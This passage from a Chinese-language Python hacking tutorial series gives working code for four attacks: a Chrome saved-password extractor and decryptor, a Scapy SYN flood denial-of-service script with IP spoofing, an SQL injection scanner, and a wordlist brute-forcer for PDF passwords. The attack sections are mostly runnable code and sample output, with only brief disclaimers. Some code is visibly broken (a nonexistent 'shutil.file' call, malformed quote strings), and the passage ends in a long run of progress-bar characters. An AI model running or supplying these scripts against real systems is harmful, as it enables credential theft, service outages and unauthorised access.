    key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
    # remove DPAPI str
    key = key[5:]
    # return decrypted key that was originally encrypted
    # using a session key derived from current user's logon credentials
    # doc: http://timgolden.me.uk/pywin32-docs/win32crypt.html
    return win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]

def decrypt_password(password, key):
    try:
        # get the initialization vector
        iv = password[3:15]
        password = password[15:]
        # generate cipher
        cipher = AES.new(key, AES.MODE_GCM, iv)
        # decrypt password
        return cipher.decrypt(password)[:-16].decode()
    except:
```

## 在 Windows 上提取 Chrome 密码

```python
try:
    return str(win32crypt.CryptUnprotectData(password, None, None, None, 0)[1])
except:
    # not supported
    return ""
```

`get_chrome_datetime()` 函数负责将 Chrome 日期格式转换为人类可读的日期时间格式。

`get_encryption_key()` 函数提取并解码用于加密密码的 AES 密钥，该密钥以 JSON 文件形式存储在 "%USERPROFILE%\AppData\Local\Google\Chrome\User Data\Local State" 路径下。

`decrypt_password()` 函数以加密密码和 AES 密钥作为参数，并返回解密后的密码版本。

以下是主函数：

```python
def main():
    # get the AES key
    key = get_encryption_key()
    # local sqlite Chrome database path
    db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local",
                           "Google", "Chrome", "User Data", "default", "Login Data")
    # the file to another location
    # as the database will be locked if chrome is currently running
    filename = "ChromeData.db"
    shutil.file(db_path, filename)
    # connect to the database
    db = sqlite3.connect(filename)
    cursor = db.cursor()
    # `logins` table has the data we need
    cursor.execute("select origin_url, action_url, username_value, password_value, date_created, date_last_used from logins order by date_created")
    # iterate over all rows
    for row in cursor.fetchall():
        origin_url = row[0]
        action_url = row[1]
        username = row[2]
        password = decrypt_password(row[3], key)
        date_created = row[4]
        date_last_used = row[5]
        if username or password:
            print(f"Origin URL: {origin_url}")
            print(f"Action URL: {action_url}")
            print(f"Username: {username}")
            print(f"Password: {password}")
        else:
            continue
        if date_created != 86400000000 and date_created:
            print(f"Creation date: {str(get_chrome_datetime(date_created))}")
        if date_last_used != 86400000000 and date_last_used:
            print(f"Last Used: {str(get_chrome_datetime(date_last_used))}")
        print("="*50)
    cursor.close()
    db.close()
    try:
        # try to remove the copied db file
        os.remove(filename)
    except:
        pass
```

首先，我们使用之前定义的 `get_encryption_key()` 函数获取加密密钥，然后将包含已保存密码的 SQLite 数据库（位于 "%USERPROFILE%\AppData\Local\Google\Chrome\User Data\default\Login Data"）复制到当前目录并连接它，这是因为当 Chrome 正在运行时，原始数据库文件会被锁定。

之后，我们对 `logins` 表执行选择查询，并遍历所有登录行，我们还解密每个密码，并将 `date_created` 和 `date_last_used` 日期时间重新格式化为更易于人类阅读的格式。

最后，我们打印凭据并从当前目录中删除数据库。

让我们调用主函数：

```python
if __name__ == "__main__":
    main()
```

输出应该类似于这种格式（显然，我分享的是假凭据）：

```
Origin URL: https://accounts.google.com/SignUp
Action URL: https://accounts.google.com/SignUp
Username: email@gmail.com
Password: rU91aQktOuqVzeq
Creation date: 2020-05-25 07:50:41.416711
Last Used: 2020-05-25 07:50:41.416711
==================================================
Origin URL: https://cutt.ly/register
Action URL: https://cutt.ly/register
Username: email@example.com
Password: AfE9P2o5f5U
Creation date: 2020-07-13 08:31:25.142499
Last Used: 2020-07-13 09:46:24.375584
========================================
```

很好，现在你意识到你的机器上有很多敏感信息，并且可以使用像这样的脚本轻松读取。

> **免责声明：** *请在你的机器上或你有权访问的机器上运行此脚本，我们不对任何误用负责。*

## 删除密码

正如你刚才看到的，Chrome 上保存的密码留在那里相当危险。现在你可能想知道如何保护自己免受此类恶意脚本的侵害。在本节中，我们将编写一个脚本来访问该数据库并从 `logins` 表中删除所有行：

```python
import sqlite3
import os

db_path = os.path.join(os.environ["USERPROFILE"], "AppData", "Local",
                       "Google", "Chrome", "User Data", "default", "Login Data")
db = sqlite3.connect(db_path)
cursor = db.cursor()
# `logins` table has the data we need
cursor.execute("select origin_url, action_url, username_value,
               password_value, date_created, date_last_used from logins order by
               date_created")
n_logins = len(cursor.fetchall())
print(f"Deleting a total of {n_logins} logins...")
cursor.execute("delete from logins")
cursor.connection.commit()
```

这将需要你关闭 Chrome 浏览器，然后运行它，以下是我的输出：

```
Deleting a total of 204 logins...
```

一旦你这次打开 Chrome，你会注意到登录表单上的自动完成功能不再存在。也运行第一个脚本，你会注意到它没有输出任何内容，所以我们已经成功地保护了自己！

## 结论

在本教程中，你学习了如何编写 Python 脚本在 Windows 上提取 Chrome 密码，以及如何删除它们以防止恶意用户访问它们。

请注意，在本教程中我们只讨论了包含登录凭据的 "Login Data" 文件。我邀请你进一步探索该目录。

如果你想提取 Chrome cookies，[本教程](https://realpython.com)将引导你以类似的方式提取和解码 Chrome cookies。

例如，有一个 "History" 文件，其中包含所有访问过的 URL 以及关键字搜索和一堆其他元数据。还有 "Cookies"、"Media History"、"Preferences"、"QuotaManager"、"Reporting and NEL"、"Shortcuts"、"Top Sites" 和 "Web Data"。

这些都是你可以访问的 SQLite 数据库，确保你制作数据库的副本，然后打开数据库，这样你就不会在每次想访问时都关闭 Chrome。

## 项目 10：在 Python 中进行 SYN 泛洪攻击

学习如何在 Python 中使用 Scapy 库执行 TCP SYN 泛洪攻击，这是一种拒绝服务攻击形式。

[SYN 泛洪](https://en.wikipedia.org/wiki/SYN_flood)攻击是一种常见的[拒绝服务攻击](https://en.wikipedia.org/wiki/Denial-of-service_attack)形式，攻击者向目标系统（可以是路由器、防火墙、入侵防御系统（IPS）等）发送一系列 SYN 请求，以消耗其资源，阻止合法客户端建立正常连接。

TCP SYN 泛洪利用了 TCP 三次握手的第一部分，由于每个使用 TCP 协议的连接都需要它，因此这种攻击被证明是危险的，并且可以导致多个网络组件瘫痪。

要理解 SYN 泛洪，我们首先需要讨论 [TCP](https://en.wikipedia.org/wiki/Transmission_Control_Protocol) 三次握手：

![TCP 三次握手](img/ce56e3401d1cf59e9d69052094d3d98b_75_0.png)

### TCP 三次握手

当客户端希望通过 TCP 协议与服务器建立连接时，客户端和服务器交换一系列消息：

- 客户端通过向服务器发送 SYN 消息来请求连接。
- 服务器以 SYN-ACK 消息响应（确认请求）。
- 客户端以 ACK 响应，然后连接开始。

SYN 泛洪攻击涉及一个恶意用户重复发送 SYN 数据包而不响应 ACK，并且通常使用不同的源端口，这使得服务器无法察觉攻击，并对每个端口的每次尝试都以 SYN-ACK 数据包响应（上图中的红色和绿色部分）。这样，服务器将很快无法响应合法客户端。

**相关教程：** [如何在 Python 中使用 Scapy 制作 DHCP 监听器](link_placeholder)。

本教程将使用 Python 中的 Scapy 库实现 SYN 泛洪攻击。首先，你需要安装 Scapy：

`pip3 install scapy`

新建一个 Python 文件并导入 Scapy：

```python
from scapy.all import *
```

我将在我的本地路由器上进行测试，其私有 IP 地址为 192.168.1.1：

```python
# 目标 IP 地址（应为测试用的路由器/防火墙）
target_ip = "192.168.1.1"
# 你想要洪泛的目标端口
target_port = 80
```

如果你想在自己的路由器上尝试，请确保你拥有正确的 IP 地址。你可以在 Windows 和 macOS/Linux 中分别通过 `ipconfig` 和 `ip route` 命令获取默认网关地址。

目标端口是 HTTP，因为我想洪泛路由器的 Web 界面。现在，让我们从 IP 层开始伪造 SYN 数据包：

```python
# 伪造 IP 数据包，将目标 IP 地址作为目的 IP 地址
ip = IP(dst=target_ip)
# 或者如果你想执行 IP 欺骗（同样有效）
# ip = IP(src=RandIP("192.168.1.1/24"), dst=target_ip)
```

我们将 `dst` 指定为目标 IP 地址。我们也可以将 `src` 地址设置为私有网络范围内的一个随机伪造 IP 地址（注释掉的代码），这同样有效。

让我们伪造 TCP 层：

```python
# 伪造一个 TCP SYN 数据包，使用随机源端口
# 并将目标端口作为目的端口
tcp = TCP(sport=RandShort(), dport=target_port, flags="S")
```

因此，我们将源端口 (`sport`) 设置为一个随机短整型（范围从 1 到 65535，就像端口一样），并将 `dport`（目的端口）设置为我们的目标端口，在本例中是 HTTP 服务。

我们还将标志设置为 "S"，表示 SYN 类型。

现在，让我们添加一些洪泛原始数据来占用网络：

```python
# 添加一些洪泛数据（本例中为 1KB）
raw = Raw(b"X"*1024)
```

太棒了，现在让我们将各层堆叠起来并发送数据包：

```python
# 堆叠各层
p = ip / tcp / raw
# 循环发送构造的数据包，直到检测到 CTRL+C
send(p, loop=1, verbose=0)
```

我们使用了 `send()` 函数，它在第 3 层发送数据包。我们将 `loop` 设置为 1 以持续发送，直到按下 CTRL+C。将 `verbose` 设置为 0 将不会在过程中打印任何内容（静默模式）。

脚本完成了！现在，在我针对路由器运行此脚本后，过了几秒钟，果然，路由器停止工作，我失去了连接：

```
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=1ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=1ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=4ms TTL=64
Reply from 192.168.1.1: bytes=32 time=3ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=4ms TTL=64
Reply from 192.168.1.1: bytes=32 time=3ms TTL=64
Reply from 192.168.1.1: bytes=32 time=2ms TTL=64
Reply from 192.168.1.1: bytes=32 time=1ms TTL=64
Request timed out.
Request timed out.
Request timed out.
```

这是在 Windows 上运行以下命令的输出：

```
$ ping -t "192.168.1.1"
```

这是从攻击者以外的另一台机器上捕获的，因此路由器不再响应。

要恢复正常，你可以停止攻击（按 CTRL+C），或者如果设备仍然没有响应，可以继续重启它。

## 结论

好了！我们完成了本教程。如果你尝试在本地计算机上运行该脚本，你会注意到计算机变得繁忙，并且延迟会显著增加。你也可以在多个终端甚至其他机器上运行该脚本，看看是否能关闭你本地计算机的网络！

## 项目 11：用 Python 构建 SQL 注入扫描器

学习如何编写一个简单的 Python 脚本，使用 Python 中的 requests 和 BeautifulSoup 来检测 Web 应用程序上的 SQL 注入漏洞。

[SQL 注入](https://en.wikipedia.org/wiki/SQL_injection)是一种代码注入技术，用于通过用户输入数据向易受攻击的 Web 应用程序执行 SQL 查询。它是最常见和最危险的 Web 黑客技术之一。

成功的 SQL 注入利用可能对数据库和整个 Web 应用程序造成大量有害损害。例如，它可以读取数据库中的敏感数据（如用户密码）、插入、修改甚至删除数据。

在本教程中，你将学习如何构建一个简单的 Python 脚本来检测 Web 应用程序中的 SQL 注入漏洞。

让我们安装本教程所需的库：

```
pip3 install requests bs4
```

让我们导入必要的模块：

```python
import requests
from bs4 import BeautifulSoup as bs
from urllib.parse import urljoin
from pprint import pprint

# 初始化一个 HTTP 会话并设置浏览器
s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Safari/537.36"
```

我们还初始化了一个 requests 会话并设置了用户代理。

由于 SQL 注入完全依赖于用户输入，我们将首先需要提取 Web 表单。幸运的是，我已经写了一篇关于[在 Python 中提取和填写表单](https://example.com)的教程，我们需要以下函数：

```python
def get_all_forms(url):
    """给定一个 `url`，返回 HTML 内容中的所有表单"""
    soup = bs(s.get(url).content, "html.parser")
    return soup.find_all("form")
```

```python
def get_form_details(form):
    """
    此函数提取关于 HTML `表单` 的所有可能有用的信息
    """
    details = {}
    # 获取表单操作（目标 URL）
    try:
        action = form.attrs.get("action").lower()
    except:
        action = None
    # 获取表单方法（POST、GET 等）
    method = form.attrs.get("method", "get").lower()
    # 获取所有输入细节，如类型和名称
    inputs = []
    for input_tag in form.find_all("input"):
        input_type = input_tag.attrs.get("type", "text")
        input_name = input_tag.attrs.get("name")
        input_value = input_tag.attrs.get("value", "")
        inputs.append({"type": input_type, "name": input_name, "value": input_value})

    # 将所有内容放入结果字典
    details["action"] = action
    details["method"] = method
    details["inputs"] = inputs
    return details
```

`get_all_forms()` 使用 [BeautifulSoup](https://www.crummy.com/software/BeautifulSoup/) 库从 HTML 中提取所有表单标签，并将它们作为 Python 列表返回，而 `get_form_details()` 函数接收单个表单标签对象作为参数，并解析有关表单的有用信息，例如操作（目标 URL）、方法（`GET`、`POST` 等）和所有输入字段属性（`type`、`name` 和 `value`）。

接下来，我们定义一个函数来告诉我们网页中是否存在 SQL 错误，这在检查 SQL 注入漏洞时会很方便：

```python
def is_vulnerable(response):
    """一个简单的布尔函数，根据页面的 `response` 判断其是否存在 SQL 注入漏洞"""
    errors = {
        # MySQL
        "you have an error in your sql syntax;",
        "warning: mysql",
        # SQL Server
        "unclosed quotation mark after the character string",
        # Oracle
        "quoted string not properly terminated",
    }
    for error in errors:
        # 如果找到其中一个错误，返回 True
        if error in response.content.decode().lower():
            return True
    # 未检测到错误
    return False
```

显然，我无法为所有数据库服务器定义错误。为了更可靠的检查，你需要[使用正则表达式](https://www.google.com/search?q=use+regular+expressions)来查找错误匹配，查看这个包含大量错误的 [XML 文件](https://www.google.com/search?q=XML+file)（被 [sqlmap](https://www.google.com/search?q=sqlmap) 工具使用）。

现在我们有了所有工具，让我们定义主函数，该函数搜索网页中的所有表单，并尝试在输入字段中放置引号和双引号字符：

```python
def scan_sql_injection(url):
    # 在 URL 上测试
    for c in ""'":
        # 将引号/双引号字符添加到 URL
        new_url = f"{url}{c}"
        print("[!] Trying", new_url)
        # 发出 HTTP 请求
        res = s.get(new_url)
        if is_vulnerable(res):
            # 在 URL 本身检测到 SQL 注入，
            # 无需继续提取表单并提交
            print("[+] SQL Injection vulnerability detected, link:", new_url)
            return
    # 在 HTML 表单上测试
    forms = get_all_forms(url)
```

print(f"[+] 在 {url} 上检测到 {len(forms)} 个表单。")
for form in forms:
    form_details = get_form_details(form)
    for c in """:
        # 我们想要提交的数据体
        data = {}
        for input_tag in form_details["inputs"]:
            if input_tag["type"] == "hidden" or input_tag["value"]:
                # 任何隐藏的或已有值的输入表单，
                # 直接将其用于表单体
                try:
                    data[input_tag["name"]] = input_tag["value"] + c
                except:
                    pass
            elif input_tag["type"] != "submit":
                # 除提交按钮外的所有其他输入，使用带有特殊字符的垃圾数据
                data[input_tag["name"]] = f"test{c}"
        # 将 URL 与 action（表单请求 URL）连接
        url = urljoin(url, form_details["action"])
        if form_details["method"] == "post":
            res = s.post(url, data=data)
        elif form_details["method"] == "get":
            res = s.get(url, params=data)
        # 测试结果页面是否存在漏洞
        if is_vulnerable(res):
            print("[+] 检测到 SQL 注入漏洞，链接：", url)
            print("[+] 表单：")
            pprint(form_details)
            break

在提取表单并提交之前，上述函数首先检查 URL 本身是否存在漏洞，这可以通过简单地将引号字符附加到 URL 来完成。

然后，我们使用 [requests](https://docs.python-requests.org/) 库发出请求，并检查响应内容是否包含我们正在寻找的错误。

之后，我们解析表单，并在找到的每个表单上使用引号字符进行提交，以下是在一个已知存在漏洞的网页上测试后的运行结果：

```python
if __name__ == "__main__":
    url = "http://testphp.vulnweb.com/artists.php?artist=1"
    scan_sql_injection(url)
```

输出：

```
[!] 尝试 http://testphp.vulnweb.com/artists.php?artist=1"
[+] 检测到 SQL 注入漏洞，链接：http://testphp.vulnweb.com/artists.php?artist=1"
```

如你所见，这个 URL 本身存在漏洞，但当我在本地存在漏洞的服务器（[DVWA](https://github.com/digininja/DVWA)）上测试时，我得到了以下输出：

```
[!] 尝试 http://localhost:8080/DVWA-master/vulnerabilities/sqli/"
[!] 尝试 http://localhost:8080/DVWA-master/vulnerabilities/sqli/'
[+] 在 http://localhost:8080/DVWA-master/vulnerabilities/sqli/ 上检测到 1 个表单。
[+] 检测到 SQL 注入漏洞，链接：http://localhost:8080/DVWA-master/vulnerabilities/sqli/
```

```
[+] 表单：
{'action': '#',
'inputs': [{'name': 'id', 'type': 'text', 'value': ''},
           {'name': 'Submit', 'type': 'submit', 'value': 'Submit'}],
'method': 'get'}
```

**注意：** 如果你想在本地存在漏洞的 Web 应用程序（如 [DVWA](https://github.com/digininja/DVWA)）上测试此脚本，你需要先登录，我已经在脚本 [这里](https://github.com/) 提供了登录 DVWA 的代码，你会在开头找到它作为注释代码。

## 结论

请注意，我已在许多存在漏洞的网站上测试过此脚本，它运行良好。但是，如果你想要更可靠的 SQL 注入工具，请考虑 [使用 sqlmap](https://sqlmap.org/)，它也是用 Python 编写的，并且自动化了检测和利用 SQL 注入漏洞的过程。

你可以通过添加利用功能来扩展此代码，[这个备忘单](https://github.com/) 可以帮助你使用正确的 SQL 命令。或者你可能想要 [提取所有网站链接](https://github.com/) 并检查所有网站页面是否存在漏洞，你也可以做到！

最后，请合乎道德地使用此代码，我们不对任何误用此代码的行为负责！

## 项目 12：使用 Python 破解 PDF 文件

学习如何使用 pikepdf、pdf2john 和其他工具在 Python 中破解受密码保护的 PDF 文件。

假设你收到了一个受密码保护的 PDF 文件，而访问它是你的首要任务，但不幸的是，你忘记了密码。因此，在这个阶段，你将寻找一种能立即给你结果的终极方法。在本教程中，你将学习如何：

- 使用 Python 中的 [pikepdf](https://pikepdf.readthedocs.io/) 库暴力破解 PDF 文件。
- 使用 [John the Ripper](https://www.openwall.com/john/) 工具提取 PDF 密码哈希并破解它。
- 使用 [iSeePassword Dr.PDF](https://www.iseepassword.com/pdf-password-recovery.html) 程序破解 PDF 密码。

首先，安装所需的依赖项：

```
pip3 install pikepdf tqdm
```

## 使用 pikepdf 破解 PDF 密码

pikepdf 是一个 Python 库，允许我们创建、操作和修复 PDF 文件。它为 [C++ QPDF 库](https://qpdf.readthedocs.io/) 提供了一个 Pythonic 的包装器。

不过，我们不会使用 pikepdf 来做这个，我们只需要打开受密码保护的 PDF 文件，如果成功，那就意味着密码正确，否则它将引发 `PasswordError` 异常：

```python
import pikepdf
from tqdm import tqdm

# 加载密码列表
passwords = [ line.strip() for line in open("wordlist.txt") ]

# 遍历密码
for password in tqdm(passwords, "解密 PDF"):
    try:
        with pikepdf.open("protected.pdf", password=password) as pdf:
            print(f"找到密码：{password}")
            break
    except pikepdf.PasswordError:
        continue
```

```python
try:
    # 打开 PDF 文件
    with pikepdf.open("foo-protected.pdf", password=password) as pdf:
        # 密码解密成功，跳出循环
        print("[+] 找到密码：", password)
        break
except pikepdf._qpdf.PasswordError as e:
    # 密码错误，继续循环
    continue
```

首先，我们从当前目录的 `wordlist.txt` 文件中加载密码列表，可以在这里 [获取](https://example.com)。你也可以使用 [rockyou 列表](https://example.com) 或任何其他大型词表。你还可以 [使用 Crunch 工具生成你自己的自定义词表](https://example.com)。

接下来，我们遍历列表，并尝试使用每个密码打开文件，通过将 `password` 参数传递给 `pikepdf.open()` 方法，如果密码不正确，这将引发 `pikepdf._qpdf.PasswordError`。

我们在这里使用了 [tqdm](https://example.com) 只是为了打印剩余单词数量的进度，查看我的结果：

```
解密 PDF：43%|
███████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████████